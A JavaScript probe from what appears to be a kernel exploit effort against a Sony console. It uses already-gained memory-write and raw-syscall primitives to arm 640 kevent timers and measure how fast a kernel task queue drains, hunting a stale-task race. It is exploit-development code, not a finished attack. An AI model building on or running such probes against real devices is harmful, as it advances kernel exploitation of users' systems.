// probe428 — measure the SceFastTaskq drain rate, no close.
//
// probe427 (K = M = 640, close 2 ms after the last expiry) was a clean 0:
// full 1:1 knote/hook reclaim did not produce a single stale-task event. That
// removes reclaim count and close order as the cause. The one number never
// measured is how fast the single worker executes the queued expiry tasks.
// Every timing choice so far (1 ms wait, 100 us wait, 2 ms wait) was a guess.
//
// This probe arms the same delayed burst as probe427 on kqA and then polls kqA
// itself at +4 ms and +12 ms after the arm returns. A poll returns exactly the
// events whose expiry task has *executed* (sony_timer_expire increments
// kn+0x40 and activates the knote), so:
//
//   n1 ~ 640  -> worker drains in under 4 ms; close must be immediate
//   n1 small, n1+n2 -> 640 -> worker is slow; probe427's zero is not drain
//   n1 = n2 = 0 -> the delayed burst never fired where we think it did
//
// Polling consumes the events but not the tasks, so the two counts are the
// cumulative processed totals at the two sample times.
//
// Rounds: 0 create kqA | 1 arm + wait 4 ms + poll + wait 8 ms + poll
//         2 wait 500 ms + poll | 3 summary
const SYS = { kqueue: 362, kevent: 363, nanosleep: 240 };
const K = 640;
const A_GUESS_NS = 3000;
const EXTRA_NS = 2000000;        // burst at ~arm_end + 2 ms
let ch = 0, tsArr = 0;
let sleep4 = 0, sleep8 = 0, sleep500 = 0, tsZero = 0;
let kqA = -1;
let armA = -2, w4 = -2, p1 = -2, w8 = -2, p2 = -2, w500 = -2, p3 = -2;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  sleep4 = malloc(16); sleep8 = malloc(16); sleep500 = malloc(16); tsZero = malloc(16);
  write64(sleep4, 0n); write64(sleep4 + 8, 4000000n);
  write64(sleep8, 0n); write64(sleep8 + 8, 8000000n);
  write64(sleep500, 0n); write64(sleep500 + 8, 500000000n);
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueA' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(EXTRA_NS + (K - 1 - i) * A_GUESS_NS));
    for (let i = 0; i < K; i++) {
      const b = ch + i * 0x20;
      write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
      write32(b + 8, 0x0011fff1);
      write32(b + 0xc, 0);
      write64(b + 0x10, tsArr + i * 16);
      write64(b + 0x18, 0n);
    }
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep4, 0], tag: 'wait4' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, 0, 0, ch, K, tsZero], tag: 'poll1' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep8, 0], tag: 'wait8' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, 0, 0, ch, K, tsZero], tag: 'poll2' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep500, 0], tag: 'wait500' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, 0, 0, ch, K, tsZero], tag: 'poll3' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { kqA = num(v[1]); return false; }
  if (R === 1) {
    armA = num(v[1]); w4 = num(v[2]); p1 = num(v[3]); w8 = num(v[4]); p2 = num(v[5]);
    beacon('P428M1', `arm=${armA}|w4=${w4}|n1=${p1}|w8=${w8}|n2=${p2}`);
    return false;
  }
  if (R === 2) {
    w500 = num(v[1]); p3 = num(v[2]);
    beacon('P428M2', `w500=${w500}|n3=${p3}`);
    return false;
  }
  beacon('P428', `kq=${kqA}|K=${K}|n1=${p1}|n2=${p2}|n3=${p3}`);
  return false;
}
function poc_finish() {}
